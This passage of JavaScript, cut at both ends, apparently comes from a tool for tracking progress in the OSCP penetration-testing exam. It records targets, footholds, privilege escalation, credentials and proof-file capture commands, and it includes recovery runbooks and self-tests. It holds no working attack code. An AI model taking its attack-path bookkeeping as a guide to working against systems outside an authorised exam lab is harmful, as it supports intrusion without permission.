 t.v15.liveStateStale=!!t.v15.liveStateStale;t.v15.staleSince=+t.v15.staleSince||0;t.v15.revalidatedAt=+t.v15.revalidatedAt||0;
 const chain=plainRecord(t.v15.chain)?t.v15.chain:{};t.v15.chain={observation:'',prerequisite:'',validation:'',primitive:'',identity:'',evidence:'',banked:false,...chain};for(const k of V16_CHAIN_KEYS)t.v15.chain[k]=String(t.v15.chain[k]??'');t.v15.chain.banked=!!t.v15.chain.banked;
 t.findings=(Array.isArray(t.findings)?t.findings:[]).filter(plainRecord).map(x=>({...x,id:x.id||v15Uuid(),epoch:Number.isFinite(+x.epoch)?+x.epoch:ep}));
 t.path=(Array.isArray(t.path)?t.path:[]).filter(plainRecord).map(x=>({...x,id:x.id||v15Uuid(),epoch:Number.isFinite(+x.epoch)?+x.epoch:ep}));
 t.timeline=(Array.isArray(t.timeline)?t.timeline:[]).filter(plainRecord).map(x=>({...x,id:x.id||v15Uuid(),epoch:Number.isFinite(+x.epoch)?+x.epoch:ep}));
 return t;
}
targets=targets.map(upgradeV16Target);
const v15NewTargetBase=newTarget;newTarget=function(){return upgradeV16Target(v15NewTargetBase())};
const v15SaveTargetsBase=saveTargets;saveTargets=function(){targets=targets.map(upgradeV16Target);v15SaveTargetsBase();renderV16ReliabilityMini()};
const v15LogEventBase=logEvent;logEvent=function(t,type,text,meta={}){v15LogEventBase(t,type,text,{...meta,v15Epoch:+t?.revertEpoch||0});if(t?.timeline?.length)t.timeline[t.timeline.length-1].epoch=+t.revertEpoch||0};

/* Stamp newly-created findings/path steps with the current revert epoch. */
const v15AddFindingBase=$('#addFinding').onclick;$('#addFinding').onclick=()=>{const t=activeTarget(),n=t?.findings?.length||0;v15AddFindingBase();if(t&&t.findings.length>n){Object.assign(t.findings[t.findings.length-1],{id:t.findings[t.findings.length-1].id||v15Uuid(),epoch:+t.revertEpoch||0});saveTargets();renderV16Chain()}};
const v15AddPathBase=$('#addPath').onclick;$('#addPath').onclick=()=>{const t=activeTarget(),n=t?.path?.length||0;v15AddPathBase();if(t&&t.path.length>n){Object.assign(t.path[t.path.length-1],{id:t.path[t.path.length-1].id||v15Uuid(),epoch:+t.revertEpoch||0});saveTargets();renderV16Chain()}};

function v15MarkRevertStale(t,oldEpoch,newEpoch){if(!t)return;t=upgradeV16Target(t);t.v15.liveStateStale=true;t.v15.staleSince=Date.now();t.v15.lastRevalidatedEpoch=Math.min(+t.v15.lastRevalidatedEpoch||oldEpoch,oldEpoch);logEvent(t,'stale',`Live state stale mark kiya, revert epoch ${oldEpoch} → ${newEpoch}`);}
const v15RevertBase=$('#logRevert').onclick;$('#logRevert').onclick=()=>{const t=targets.find(x=>x.id===$('#revertTarget').value),old=+t?.revertEpoch||0;v15RevertBase();if(t&&(+t.revertEpoch||0)>old){v15MarkRevertStale(t,old,+t.revertEpoch);saveTargets();renderV16Chain()}};
function v15Revalidate(t){if(!t)return;t.v15=t.v15||{};t.v15.lastRevalidatedEpoch=+t.revertEpoch||0;t.v15.liveStateStale=false;t.v15.revalidatedAt=Date.now();t.needsReestablish=false;logEvent(t,'revalidate',`Live state revalidate ho gaya, revert epoch ${t.revertEpoch||0}`);saveTargets();renderReverts();}

function v15StaleItems(t){if(!t)return[];const ep=+t.revertEpoch||0,out=[];const stale=t.v15?.liveStateStale||(+t.v15?.lastRevalidatedEpoch||0)<ep;
 if(!stale)return out;
 if(t.status?.foothold)out.push('foothold shell/session');if(t.status?.privesc)out.push('privileged shell/session');if(hasSignal(t,'internal'))out.push('pivot/tunnel/route state');
 if((t.findings||[]).some(f=>+f.epoch<ep&&['prereq','high','exploited'].includes(f.confidence)))out.push('pre-revert validated/exploited findings');
 if((t.path||[]).some(p=>+p.epoch<ep&&['foothold','privesc','lateral'].includes(p.type)&&p.result!=='dead-end'))out.push('pre-revert live attack-path state');
 out.push('uploaded tools / target-side changes / temporary sessions');return [...new Set(out)];
}

function v15StateIssuesFor(state){
 const ts=state.targets||[],cs=state.credentials||[],ev=state.evidenceVault||[],active=state.activeTargetId||'',issues=[];const add=(p,title,why,targetId='')=>issues.push({p,title,why,targetId});
 const ids=ts.map(t=>t.id).filter(Boolean),seen=new Set(),dups=new Set();for(const id of ids){if(seen.has(id))dups.add(id);seen.add(id)}if(dups.size)add(0,'Duplicate target IDs hain',`Duplicate IDs: ${[...dups].join(', ')}`);
 if(ts.length&&(!active||!ids.includes(active)))add(0,'Active target missing target ki taraf ishara karta hai',`activeTargetId=${active||'(empty)'}`);
 const idset=new Set(ids);for(const c of cs){if(c.sourceTarget&&!idset.has(c.sourceTarget))add(1,'Orphan credential source hai',`${c.user||'credential'} ${c.sourceTarget} ki taraf ishara karta hai`)}
 for(const e of ev){if(e.targetId&&!idset.has(e.targetId))add(1,'Orphan evidence entry hai',`${e.name||'evidence'} ${e.targetId} ki taraf ishara karta hai`)}
 const totalPossible=ts.reduce((n,t)=>n+(+t.pointsPossible||0),0),totalAwarded=ts.reduce((n,t)=>n+(+t.pointsAwarded||0),0);if(totalPossible>100)add(0,'Configured possible points exam total se zyada hain',`${totalPossible}/100 — objective values Exam Control Panel se copy karo`);if(totalAwarded>100)add(0,'Mile hue points ka estimate exam total se zyada hai',`${totalAwarded}/100 — is par bharosa karne se pehle local scoring theek karo`);
 for(const t0 of ts){const t=upgradeV16Target({...t0});if(!t.id)add(0,'Target ki ID missing hai',t.ip||t.host||'unnamed');if(!t.ip)add(2,'Target ka IP nahi hai',t.host||t.id,t.id);
  if((+t.pointsPossible||0)>0&&(+t.pointsAwarded||0)>(+t.pointsPossible||0))add(0,'Awarded points exceed possible points se zyada hain',`${targetLabel(t)}: ${t.pointsAwarded}/${t.pointsPossible}`,t.id);
  if((+t.pointsAwarded||0)<0)add(1,'Negative awarded points hain',targetLabel(t),t.id);
  if(t.stage==='complete'&&closureItems(t).some(x=>!x.ok))add(0,'Complete target ka closure missing hai',closureItems(t).filter(x=>!x.ok).map(x=>x.l).join('; '),t.id);
  if(v15StaleItems(t).length)add(0,'Revert ke baad live state stale hai',`${targetLabel(t)}: ${v15StaleItems(t).join(', ')}`,t.id);
  const pids=(t.path||[]).map(x=>x.id).filter(Boolean);if(new Set(pids).size!==pids.length)add(1,'Duplicate attack-path entry IDs hain',targetLabel(t),t.id);
  const fids=(t.findings||[]).map(x=>x.id).filter(Boolean);if(new Set(fids).size!==fids.length)add(1,'Duplicate finding IDs hain',targetLabel(t),t.id);
 }
 return issues.sort((a,b)=>a.p-b.p);
}
function v15StateIssues(){return v15StateIssuesFor({targets,credentials,evidenceVault,activeTargetId})}
function v15SafeRepairPreview(){const r=[];if(targets.length&&(!activeTargetId||!targets.some(t=>t.id===activeTargetId)))r.push('Active target pehle valid target par set karo.');for(const t of targets){if(!t.v15)r.push(`${targetLabel(t)} ke liye reliability state initialize karo.`);if((t.path||[]).some(x=>!x.id||!Number.isFinite(+x.epoch)))r.push(`${targetLabel(t)} ke liye missing path IDs/epochs stamp karo.`);if((t.findings||[]).some(x=>!x.id||!Number.isFinite(+x.epoch)))r.push(`${targetLabel(t)} ke liye missing finding IDs/epochs stamp karo.`)}return r}
function v15ApplySafeRepair(){targets=targets.map(upgradeV16Target);if(targets.length&&(!activeTargetId||!targets.some(t=>t.id===activeTargetId)))activeTargetId=targets[0].id;saveTargets();saveOps();toast('Safe repair apply ho gaya — koi record delete nahi hua')}

function v15ScoreActions(t){if(!t)return[];const q=attentionQueue(t),rows=[];if(v15StaleItems(t).length)rows.push({title:'Revert ke baad live state revalidate karo',tag:'[STATE:STALE]',why:v15StaleItems(t).join(', '),score:99,parts:['+99 stale live-state blocker']});for(const x of q){let score={0:100,1:84,2:66,3:48,4:30}[x.p]??40,parts=[`base ${score} priority P se${x.p}`];if(x.kind==='evidence'){score+=15;parts.push('+15 evidence/points closure')}if(x.kind==='credential'){score+=10;parts.push('+10 credential coverage')}if(x.kind==='finding'){score+=7;parts.push('+7 high-signal validation')}if(x.kind==='coverage'){score+=3;parts.push('+3 explicit enumeration gap')}if(t.needsReestablish&&x.kind!=='evidence'){score-=12;parts.push('-12 target live state phir establish nahi hua')}score=Math.max(0,Math.min(100,score));rows.push({...x,score,parts})}return rows.sort((a,b)=>b.score-a.score).slice(0,8)}
function v15Debt(t){if(!t)return{credential:0,coverage:0,evidence:0,validation:0,output:0};const credential=credentialDebts().filter(d=>d.t.id===t.id).length,coverage=uncoveredServices(t).reduce((n,x)=>n+x.missing.length,0),evidence=closureItems(t).filter(x=>!x.ok).length,validation=(t.findings||[]).filter(f=>['prereq','high'].includes(f.confidence)).length,output=analyzerDetections.filter(x=>x.selected&&!x.skipApply).length;return{credential,coverage,evidence,validation,output}}

function v15Chain(t){return upgradeV16Target(t).v15.chain}
function v15ChainChecks(t){if(!t)return[];const c=v15Chain(t),labels={observation:'Concrete observation record ki',prerequisite:'Exploit prerequisite bataya gaya',validation:'Prerequisite validation record kiya',primitive:'Controlled primitive record kiya',identity:'Resulting identity/access record kiya',evidence:'Evidence/closure record kiya'};const out=V16_CHAIN_KEYS.map(k=>({k,label:labels[k],ok:!!String(c[k]||'').trim()}));out.push({k:'banked',label:'Points/evidence bank hue',ok:!!c.banked});return out}
function v15SeedChainFromState(t){if(!t)return;const c=v15Chain(t),high=(t.findings||[]).filter(f=>['prereq','high','exploited'].includes(f.confidence)).map(f=>f.title).slice(0,3),validated=(t.path||[]).filter(p=>['validated','success'].includes(p.result)).map(p=>p.label).slice(-3),success=(t.path||[]).filter(p=>p.result==='success').map(p=>`${p.type}: ${p.label}`).slice(-3);c.observation=c.observation||high.join(' · ')||`Signals: ${(t.signals||[]).join(', ')}`;c.prerequisite=c.prerequisite||high.join(' · ');c.validation=c.validation||validated.join(' · ');c.primitive=c.primitive||success.join(' · ');c.identity=c.identity||(t.status?.privesc?'root/SYSTEM mila — exact identity se replace karo':t.status?.foothold?'foothold mila — exact identity se replace karo':'');const ci=closureItems(t);c.evidence=c.evidence||ci.filter(x=>x.ok).map(x=>x.l).join(' · ');c.banked=c.banked||((t.status?.local||t.status?.proof)&&ci.length>0&&ci.every(x=>x.ok));saveTargets()}
function v15ReproItems(t){if(!t)return[];const corpus=reportCorpus(t).toLowerCase(),idTokens=[t.ip,t.host].filter(Boolean).map(x=>String(x).toLowerCase());const items=[];const add=(l,ok)=>items.push({l,ok:!!ok});add('Reproducibility material me target identity/IP dikh raha hai',idTokens.some(x=>corpus.includes(x)));add('Foothold/vector description record ki',!t.status?.foothold||String(t.report?.foothold||'').trim().length>=15);add('Exact commands/reproduction notes record kiye',String(t.report?.commands||'').trim().length>=20);add('Privilege-escalation reasoning record ki',!t.status?.privesc||String(t.report?.privesc||'').trim().length>=15);add('Command Journal me supporting history hai',(t.journal||[]).length>0);for(const x of closureItems(t))add(x.l,x.ok);add('Koi P0 consistency blocker nahi hai',!consistencyAudit(t).some(x=>x.p===0));return items}

function v15BackupValidate(o){const issues=[];if(!o||typeof o!=='object'||Array.isArray(o))return{ok:false,issues:['JSON object nahi hai']};if(!Array.isArray(o.targets))issues.push('targets array missing hai');if(Array.isArray(o.targets)){if(o.targets.some(x=>!x||typeof x!=='object'||!String(x.id||'').trim()))issues.push('missing ID wala target hai');if(o.targets.some(x=>x&&x.id&&!validRecordId(x.id)))issues.push('invalid ID wala target hai');if(new Set(o.targets.map(x=>x?.id)).size!==o.targets.length)issues.push('duplicate target IDs hain')}if(o.credentials!==undefined&&!Array.isArray(o.credentials))issues.push('credentials ek array hona chahiye');if(Array.isArray(o.credentials)){if(o.credentials.some(x=>!x||typeof x!=='object'||!String(x.id||'').trim()))issues.push('missing ID wala credential hai');if(o.credentials.some(x=>x&&x.id&&!validRecordId(x.id)))issues.push('invalid ID wala credential hai');if(new Set(o.credentials.map(x=>x?.id)).size!==o.credentials.length)issues.push('duplicate credential IDs hain');if(o.credentials.some(c=>c?.checks!==undefined&&(typeof c.checks!=='object'||Array.isArray(c.checks)||c.checks===null)))issues.push('credential checks ek object hona chahiye');if(o.credentials.some(c=>c?.checks&&Object.values(c.checks).some(v=>!V7_MATRIX_STATES.includes(v))))issues.push('credential checks me invalid state hai')}if(o.evidenceVault!==undefined&&!Array.isArray(o.evidenceVault))issues.push('evidenceVault ek array hona chahiye');if(Array.isArray(o.evidenceVault)&&o.evidenceVault.some(x=>x?.id!==undefined&&!validRecordId(x.id)))issues.push('invalid ID wala evidence hai');if(o.version!==undefined&&(!Number.isFinite(+o.version)||+o.version<1))issues.push('invalid backup version hai');if(o.version&&+o.version>SESSION_SCHEMA_VERSION)issues.push(`backup schema ${o.version} supported schema se naya hai ${SESSION_SCHEMA_VERSION}`);if(Array.isArray(o.targets)&&o.activeTargetId&&!o.targets.some(t=>t.id===o.activeTargetId))issues.push('activeTargetId orphaned hai');return{ok:issues.length===0,issues,stats:{app:o.app||'unknown',version:o.version||'unknown',targets:o.targets?.length||0,credentials:o.credentials?.length||0,evidence:o.evidenceVault?.length||0}}}
const v20BackupValidateBase=v15BackupValidate;
v15BackupValidate=function(o){
 const r=v20BackupValidateBase(o),issues=[...r.issues],isRecord=v=>v&&typeof v==='object'&&!Array.isArray(v),needRecord=(k)=>{if(o?.[k]!==undefined&&!isRecord(o[k]))issues.push(`${k} ek object hona chahiye`)};
 ['settings','boardConfig','guardConfig','expertPrefs','freshnessState','preExamState','examClock','revertState','submissionState','windowsStrategyState','adFastPathState','adEdgePlannerState','credentialRouteState','rubeusRouteState','examRuleLockState','accessLadderState'].forEach(needRecord);
 if(o?.favorites!==undefined&&!Array.isArray(o.favorites))issues.push('favorites ek array hona chahiye');
 if(isRecord(o?.revertState)&&o.revertState.ledger!==undefined&&!Array.isArray(o.revertState.ledger))issues.push('revertState.ledger ek array hona chahiye');
 if(isRecord(o?.guardConfig)&&o.guardConfig.entries!==undefined&&!Array.isArray(o.guardConfig.entries))issues.push('guardConfig.entries ek array hona chahiye');
 if(Array.isArray(o?.evidenceVault)){const ids=o.evidenceVault.map(x=>x?.id).filter(Boolean);if(new Set(ids).size!==ids.length)issues.push('duplicate evidence IDs hain')}
 if(Array.isArray(o?.targets)&&o.targets.some(t=>t?.ports!==undefined&&!Array.isArray(t.ports)))issues.push('target ports arrays hone chahiye');
 if(Array.isArray(o?.targets)&&o.targets.some(t=>t?.status!==undefined&&!isRecord(t.status)))issues.push('target status ek object hona chahiye');
 if(Array.isArray(o?.targets)&&o.targets.some(t=>t?.evidence!==undefined&&!isRecord(t.evidence)))issues.push('target evidence ek object hona chahiye');
 if(Array.isArray(o?.targets)&&o.targets.some(t=>t?.report!==undefined&&!isRecord(t.report)))issues.push('target report ek object hona chahiye');
 return{...r,ok:issues.length===0,issues:[...new Set(issues)]};
};
function assertRestorableBackup(o){const r=v15BackupValidate(o);if(!r.ok)throw new Error('Backup validation fail ho gaya: '+r.issues.join('; '));return o}

const CAPTURE_DEFAULTS={
 linux:{proof:'/root/proof.txt',local:'/home/USER/local.txt'},
 cmd:{proof:'C:\\Users\\Administrator\\Desktop\\proof.txt',local:'C:\\Users\\USER\\Desktop\\local.txt'},
 powershell:{proof:'C:\\Users\\Administrator\\Desktop\\proof.txt',local:'C:\\Users\\USER\\Desktop\\local.txt'}
};
function buildCaptureCommand(platform,path){
 const clean=String(path||'').replace(/[\r\n]/g,' ').trim();
 if(platform==='cmd')return`hostname & whoami & ipconfig | findstr /I "IPv4" & cd & type "${clean.replace(/"/g,'""')}"`;
 if(platform==='powershell')return`hostname; whoami; ipconfig | Select-String 'IPv4'; Get-Location; type '${clean.replace(/'/g,"''")}'`;
 return`hostname; id; ip addr | grep 'inet '; pwd; cat -- '${clean.replace(/'/g,"'\"'\"'")}'`;
}
function captureFileName(target,kind){
 /* #909: the Bank pattern TARGET_local_YYYYMMDD-HHMMZ.png (UTC stamp). */
 const raw=[target?.host,target?.ip].map(x=>String(x||'').trim()).filter(Boolean).join('-').toUpperCase()||'TARGET';
 const stem=raw.replace(/[^A-Z0-9._-]+/g,'-').replace(/^[._-]+|[._-]+$/g,'').slice(0,80)||'TARGET';
 const d=new Date(),p=n=>String(n).padStart(2,'0');
 return`${stem}_${kind==='local'?'local':'proof'}_${d.getUTCFullYear()}${p(d.getUTCMonth()+1)}${p(d.getUTCDate())}-${p(d.getUTCHours())}${p(d.getUTCMinutes())}Z.png`;
}
function capturePathIssue(platform,path){
 const value=String(path||'').trim();if(!value)return'Flag ka original absolute path daalo.';
 if(/(^|[\\/])USER([\\/]|$)|[<>]/i.test(value))return'USER ya angle-bracket placeholders ko exact path se replace karo.';
 if(platform==='linux'&&!value.startsWith('/'))return'Linux proof paths absolute hone chahiye (/ se shuru).';
 if(platform!=='linux'&&!/^([a-z]:\\|\\\\)/i.test(value))return'Windows proof paths absolute hone chahiye (drive ya UNC path).';
 return'';
}
function renderCaptureCommand(resetPath=false){
 const platform=$('#capturePlatform'),kind=$('#captureKind'),path=$('#capturePath'),out=$('#captureCommand'),file=$('#captureFilename'),warning=$('#capturePathWarning'),copy=$('#copyCaptureCommand');if(!platform||!kind||!path||!out)return;
 if(resetPath||!path.value){path.value=CAPTURE_DEFAULTS[platform.value]?.[kind.value]||'';path.defaultValue=path.value;}
 out.textContent=buildCaptureCommand(platform.value,path.value);
 const issue=capturePathIssue(platform.value,path.value);path.classList.toggle('inputWarn',!!issue);path.setAttribute('aria-invalid',issue?'true':'false');if(warning)warning.textContent=issue?`⚠ ${issue}`:'✓ Concrete absolute path ready hai — confirm karo ki ye flag ki original location hai.';if(copy)copy.disabled=!!issue;
 if(file)file.textContent=captureFileName(activeTarget(),kind.value);
}
function simpleRiskSummary(){
 const atRiskTargets=targets.filter(t=>{const items=closureItems(t);return items.length>0&&items.some(x=>!x.ok)}).sort((a,b)=>closureItems(b).filter(x=>!x.ok).length-closureItems(a).filter(x=>!x.ok).length);
 const staleTargets=targets.filter(t=>v15StaleItems(t).length>0);
 return{total:targets.length,points:targets.reduce((n,t)=>n+(+t.pointsAwarded||0),0),planningTarget:rawPlanningTarget(),atRiskTargets,staleTargets,credentialDebt:credentialDebts().length,lastSnapshot:autosnapshots[0]?.at||0};
}
function renderSimpleRiskStrip(){
 const root=$('#simpleRiskStrip'),open=$('#simpleRiskOpen');if(!root)return;const r=simpleRiskSummary(),snap=r.lastSnapshot?new Date(r.lastSnapshot).toLocaleString():'abhi koi nahi';
 root.innerHTML=`<div class="riskMetric"><b>${r.points}</b>recorded raw point estimate (sirf planning)</div><div class="riskMetric ${r.total?'':'warn'}"><b>${r.total}</b>target${r.total===1?'':'s'} tracked hain</div><div class="riskMetric ${r.atRiskTargets.length?'bad':'good'}"><b>${r.atRiskTargets.length}</b>access hai, lekin closure adhoora hai</div><div class="riskMetric ${r.staleTargets.length?'warn':'good'}"><b>${r.staleTargets.length}</b>revert ke baad stale hain</div><div class="riskMetric ${r.credentialDebt?'warn':'good'}"><b>${r.credentialDebt}</b>untested credential/service pair${r.credentialDebt===1?'':'s'}</div><div class="riskMetric ${r.lastSnapshot?'good':'warn'}"><b>${r.lastSnapshot?'✓':'○'}</b>secret-field-free recovery point<div class="tiny">${esc(snap)}</div></div>`;
 if(open){const next=r.atRiskTargets[0]||r.staleTargets[0]||targets[0];open.disabled=!next;open.textContent=r.atRiskTargets.length?'Unbanked target kholo →':r.staleTargets.length?'Stale target kholo →':r.total?'Current target kholo →':'Target add karo →'}
}
function openHighestRisk(){
 const r=simpleRiskSummary(),t=r.atRiskTargets[0]||r.staleTargets[0]||activeTarget()||targets[0];if(!t){switchView('workspaceView');return}setActiveTarget(t.id);switchView(r.atRiskTargets.includes(t)?'reportsView':'workspaceView');}
function renderSimplePointProtection(){
 const box=$('#simplePointProtectionStatus');if(!box)return;const t=activeTarget();
 if(!t){box.className='pointStatus';box.innerHTML='<b>Koi active target nahi hai.</b><div class="tiny">Current exam target add karo, phir ye gate saaf dikhayega ki points safe hone se pehle kya baki hai.</div><button class="btn" id="simplePointOpenTarget">Target add / select karo →</button>';const b=$('#simplePointOpenTarget');if(b)b.onclick=()=>switchView('workspaceView');return}
 const items=closureItems(t),missing=items.filter(x=>!x.ok),done=items.length-missing.length,hasAccess=!!(t.status?.foothold||t.status?.local||t.status?.privesc||t.status?.proof),next=attentionQueue(t)[0];
 box.className=`pointStatus ${hasAccess?(missing.length?'due':'safe'):''}`;
 box.innerHTML=`<div class="row" style="justify-content:space-between;align-items:flex-start"><div><b>${esc(targetLabel(t))}</b> · ${esc(String(t.stage||phaseFor(t)))}</div><b>${done}/${items.length} closure checks</b></div><div class="pointRail">${items.length?items.map(x=>`<span class="${x.ok?'ok':'miss'}">${x.ok?'✓':'○'} ${esc(x.l)}</span>`).join(''):'<span>Foothold/local access record hote hi closure activate ho jata hai.</span>'}</div><div class="tiny"><b>Abhi karo:</b> ${esc(missing.length?'Poora karo: '+missing[0].l:(next?.title||'Agla action likho; thakaan badh rahi hai to 5–10 minute break lo.'))}</div>`;
}
function renderV16ReliabilityMini(){renderSimplePointProtection();renderSimpleRiskStrip()}
function renderV16Chain(){const t=activeTarget();const s=$('#v15ChainTarget');if(s){s.innerHTML=targets.map(x=>`<option value="${esc(x.id)}">${esc(targetLabel(x))}</option>`).join('')||'<option>No targets</option>';s.value=t?.id||''}if(!t)return;const c=v15Chain(t);for(const k of V16_CHAIN_KEYS){const el=$('#v15Chain'+k[0].toUpperCase()+k.slice(1));if(el)el.value=c[k]||''}$('#v15ChainBanked').checked=!!c.banked;const checks=v15ChainChecks(t);$('#v15ChainStatus').innerHTML=checks.map(x=>`<div class="v15ChainStatus ${x.ok?'ok':'miss'}">${x.ok?'✅':'❌'} ${esc(x.label)}</div>`).join('');$('#v15ChainRepro').innerHTML=v15ReproItems(t).map(x=>`<div class="closureItem ${x.ok?'ok':'miss'}">${x.ok?'✅':'❌'} ${esc(x.l)}</div>`).join('')}
function renderV16(){renderV16Chain();renderSimplePointProtection();renderSimpleRiskStrip();renderCaptureCommand(false)}

const v16PointSetActiveBase=setActiveTarget;setActiveTarget=function(id){v16PointSetActiveBase(id);renderSimplePointProtection();renderSimpleRiskStrip();renderCaptureCommand(false)};
const v16SaveOpsBase=saveOps;saveOps=function(){v16SaveOpsBase();renderSimpleRiskStrip()};
const v16SnapshotNowBase=snapshotNow;snapshotNow=function(reason='manual'){const ok=v16SnapshotNowBase(reason);renderSimpleRiskStrip();return ok};
for(const id of ['capturePlatform','captureKind']){const e=$('#'+id);if(e)e.onchange=()=>renderCaptureCommand(true)}
if($('#capturePath'))$('#capturePath').oninput=()=>renderCaptureCommand(false);
if($('#copyCaptureCommand'))$('#copyCaptureCommand').onclick=async()=>await guardedCopyText($('#captureCommand').textContent,'Proof command',null,{statusEl:$('#copyCaptureCommand')});
if($('#copyCaptureFilename'))$('#copyCaptureFilename').onclick=async()=>{const ok=await copyText($('#captureFilename').textContent);setCopyStatus($('#copyCaptureFilename'),ok,'Screenshot filename copy ho gaya','Copy blocked ho gaya');toast(ok?'Screenshot filename copy ho gaya':'Copy blocked ho gaya')};
if($('#simpleRiskOpen'))$('#simpleRiskOpen').onclick=openHighestRisk;
if($('#simpleSnapshotNow'))$('#simpleSnapshotNow').onclick=()=>{snapshotNow('simple start');toast('Secret-free recovery point ban gaya')};
const v23PreRevertSnapshot=$('#v23PreRevertSnapshot');if(v23PreRevertSnapshot)v23PreRevertSnapshot.onclick=()=>{const t=activeTarget();snapshotNow(`pre-revert ${t?targetLabel(t):'current target'}`);toast('Pre-revert recovery point save ho gaya')};

$('#v15ChainTarget').onchange=e=>{setActiveTarget(e.target.value);renderV16Chain();};
$('#v15SeedChain').onclick=()=>{v15SeedChainFromState(activeTarget());renderV16Chain()};
$('#v15SaveChain').onclick=()=>{const t=activeTarget();if(!t)return;const c=v15Chain(t);for(const k of V16_CHAIN_KEYS){const el=$('#v15Chain'+k[0].toUpperCase()+k.slice(1));c[k]=el.value.trim()}c.banked=$('#v15ChainBanked').checked;saveTargets();renderV16Chain();toast('Causal chain save ho gayi')};
$('#v15OpenReport').onclick=()=>{switchView('reportsView');renderReport()};



const V16_RUNBOOKS={
 'VPN / routing':`1. Confirm karo ki tun0 hai aur uska expected address hai.\n2. ip route aur exam subnet route check karo.\n3. Ek known target IP se test karo.\n4. VPN failure ko DNS failure se alag karo.\n5. Agar connectivity/target infrastructure toota hai, to timestamp + symptoms record karo aur turant proctor/support se sampark karo.\n6. Jab tak network layer prove na ho, attack hypothesis mat badlo.`,
 'Kerberos / AD auth':`1. Domain/DC sahi resolve karo.\n2. Attacker time DC se compare karo; clock skew theek karo.\n3. FQDN / realm / SPN spelling confirm karo.\n4. Credential format aur account scope confirm karo.\n5. 88/389/445 reachability confirm karo.\n6. Tools badalne se pehle ek minimal authentication check phir chalao.`,
 'Target badal gaya / revert':`1. Revert Ledger aur current target epoch check karo.\n2. Shell, tunnel, uploads, service/task edits aur temporary sessions ko stale samjho.\n3. Apne recorded steps se original foothold phir establish karo.\n4. Exact privilege/configuration prerequisite phir validate karo.\n5. Live state revalidated tabhi mark karo jab prove kar lo.\n6. Banked historical screenshots/proof evidence rehte hain; live-state assumptions nahi.`,
 'Tool achanak toot gaya':`1. Exact error/output inspect karo.\n2. Smart quotes/dashes/hidden characters sanitize karo.\n3. Local -h/--help aur --version chalao.\n4. IP/hostname/user/domain/LHOST aur route verify karo.\n5. Hypothesis strong rahe to EK alternate implementation/manual validation try karo.\n6. Dono implementations wahi prerequisite par fail hon to hypothesis kill/park karo.`,
 'Console / session failure':`1. Browser storage clear mat karo.\n2. Sabse naya session backup bina restore kiye test karo.\n3. Autosnapshots aur Session Health inspect karo.\n4. Recovery se pehle jo readable current state hai use export karo.\n5. Restore tabhi karo jab backup integrity check confirm kare ki schema usable hai.\n6. Restore ke baad State Integrity Doctor aur Functional Self-Test chalao.`,
 'Evidence / report failure':`1. Jab passing points is evidence par depend hon to attack roko.\n2. Confirm karo ki proof interactive shell me original location se aaya.\n3. Confirm karo ki screenshot me target IP visible hai.\n4. Confirm karo ki proof value attack end se pehle submit hua tha.\n5. Asli evidence directory par evidence-file audit chalao.\n6. Reproduction gate aur Submission Gate chalao; archive contents verify karne ke liye 7z l use karo, upload-site MD5 ko local md5sum se compare karo, phir Submit File click karo.`
};
function renderV16Disaster(){const root=$('#v15DisasterButtons');root.innerHTML=Object.keys(V16_RUNBOOKS).map(k=>`<button class="btn v15RunbookBtn" data-runbook="${esc(k)}"><b>${esc(k)}</b><br><span class="tiny">Deterministic recovery kholo</span></button>`).join('');$$('.v15RunbookBtn').forEach(b=>b.onclick=()=>{$('#v15RunbookTitle').textContent=b.dataset.runbook;$('#v15Runbook').textContent=V16_RUNBOOKS[b.dataset.runbook]})}

/* V19 functional self-tests: pure/deterministic and restore global arrays after each test. */
const V16_SELF_TESTS=[
 ['Storage namespace backward-compatible rehta hai',()=>[STORE==='oscp_v16_',STORE]],
 ['Target upgrade reliability chain initialize karta hai',()=>{const t=upgradeV16Target({id:'x',status:{},signals:[],path:[],findings:[],timeline:[]});return[!!t.v15?.chain,'chain='+!!t.v15?.chain]}],
 ['Integrity duplicate target IDs pakadti hai',()=>{const x=v15StateIssuesFor({targets:[{id:'a',status:{},path:[],findings:[]},{id:'a',status:{},path:[],findings:[]}],credentials:[],evidenceVault:[],activeTargetId:'a'});return[x.some(i=>i.title==='Duplicate target IDs hain'),x.map(i=>i.title).join('|')]}],
 ['Integrity orphan credential pakadti hai',()=>{const x=v15StateIssuesFor({targets:[{id:'a',status:{},path:[],findings:[]}],credentials:[{user:'u',sourceTarget:'z'}],evidenceVault:[],activeTargetId:'a'});return[x.some(i=>i.title==='Orphan credential source hai'),x.map(i=>i.title).join('|')]}],
 ['Backup validator current session schema accept karta hai',()=>{const r=v15BackupValidate({app:'OSCP-V19',version:SESSION_SCHEMA_VERSION,targets:[{id:'a'}],credentials:[],activeTargetId:'a'});return[r.ok,JSON.stringify(r)]}],
 ['Timer elements boot par hain',()=>{const m=window.__OSCP_TIMER_ELEMENTS_MISSING__||[];return[m.length===0,m.length?'missing hai: '+m.join(','):'saare maujood hain']}],
 ['Session payload wrapper fields round-trip karta hai',()=>{const p=sessionPayload(false),q=JSON.parse(JSON.stringify(p));const keys=['boardConfig','guardConfig','expertPrefs','freshnessState','preExamState','examClock','revertState','submissionState','adWinningSteps','linuxStrategyState','windowsStrategyState','examRuleLockState'];const missing=keys.filter(k=>!(k in q));return[missing.length===0,missing.length?'missing hai: '+missing.join(','):'all '+keys.length+' maujood hain']}],
 ['Backup validator orphan active target reject karta hai',()=>{const r=v15BackupValidate({version:SESSION_SCHEMA_VERSION,targets:[{id:'a'}],activeTargetId:'z'});return[!r.ok,r.issues.join('|')]}],
 ['Revert stale detector fire hota hai',()=>{const t=upgradeV16Target({id:'a',revertEpoch:2,status:{foothold:true},signals:[],path:[],findings:[],timeline:[],v15:{lastRevalidatedEpoch:1,liveStateStale:true}});return[v15StaleItems(t).length>0,v15StaleItems(t).join('|')]}],
 ['Revalidated target stale detector clear karta hai',()=>{const t=upgradeV16Target({id:'a',revertEpoch:2,status:{},signals:[],path:[],findings:[],timeline:[],v15:{lastRevalidatedEpoch:2,liveStateStale:false}});return[v15StaleItems(t).length===0,'stale='+v15StaleItems(t).length]}],
 ['Causal chain missing links report karti hai',()=>{const t=upgradeV16Target({id:'a',status:{},signals:[],path:[],findings:[],timeline:[],v15:{chain:{observation:'fact'}}});return[v15ChainChecks(t).filter(x=>!x.ok).length>=5,v15ChainChecks(t).map(x=>`${x.k}:${x.ok}`).join('|')]}],
